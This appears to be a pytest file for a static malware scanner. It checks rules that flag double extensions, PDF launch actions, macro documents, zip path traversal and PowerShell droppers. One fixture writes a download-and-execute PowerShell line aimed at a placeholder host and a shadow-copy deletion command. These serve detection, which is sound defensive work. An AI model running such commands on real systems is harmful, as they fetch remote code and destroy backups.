from __future__ import annotations

import zipfile
from pathlib import Path

from satae.domain import Severity
from satae.static.pe import extract_pe_info
from satae.static.rules import (
    evaluate_file_type_mismatch,
    evaluate_filename,
    evaluate_non_pe,
    evaluate_pe,
)


def test_double_extension_is_flagged() -> None:
    findings = evaluate_filename("invoice.pdf.exe")
    assert findings
    assert findings[0].severity == Severity.HIGH


def test_type_mismatch_is_flagged() -> None:
    findings = evaluate_file_type_mismatch("report.pdf", b"MZ\x90\x00")
    assert any(item.rule_id == "TYPE010" for item in findings)


def test_pdf_javascript_and_launch(tmp_path: Path) -> None:
    path = tmp_path / "invoice.pdf"
    path.write_bytes(b"%PDF-1.4\n/OpenAction /JavaScript /Launch /EmbeddedFile\n%%EOF")
    findings = evaluate_non_pe(path, ".pdf")
    ids = {item.rule_id for item in findings}
    assert {"PDF001", "PDF002", "PDF003", "PDF004"} <= ids
    assert any(item.critical for item in findings)


def test_powershell_dropper_rules(tmp_path: Path) -> None:
    path = tmp_path / "update.ps1"
    path.write_text(
        "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')\n"
        "vssadmin delete shadows /all /quiet\n",
        encoding="utf-8",
    )
    findings = evaluate_non_pe(path, ".ps1")
    ids = {item.rule_id for item in findings}
    assert "SCRIPT011" in ids
    assert "SCRIPT012" in ids
    assert "SCRIPT015" in ids


def test_archive_executable_and_traversal(tmp_path: Path) -> None:
    path = tmp_path / "package.zip"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("readme.txt", "hello")
        archive.writestr("setup.exe", b"MZ" + b"\x00" * 64)
        archive.writestr("../escape.txt", "nope")
    findings = evaluate_non_pe(path, ".zip")
    ids = {item.rule_id for item in findings}
    assert "ZIP010" in ids
    assert "ZIP012" in ids


def test_macro_enabled_document(tmp_path: Path) -> None:
    path = tmp_path / "invoice.docm"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("word/vbaProject.bin", b"not a real macro")
        archive.writestr("word/document.xml", "<w:document/>")
    findings = evaluate_non_pe(path, ".docm")
    assert any(item.rule_id == "DOC010" for item in findings)


def test_windows_system_binary_has_no_critical_api_false_positive() -> None:
    import os

    notepad = Path(os.environ.get("WINDIR", r"C:\Windows")) / "System32" / "notepad.exe"
    if not notepad.exists():
        return
    info = extract_pe_info(notepad)
    findings = evaluate_pe(info, notepad.name)
    assert info.is_pe
    assert info.feature_vector
    assert not any(item.critical for item in findings)
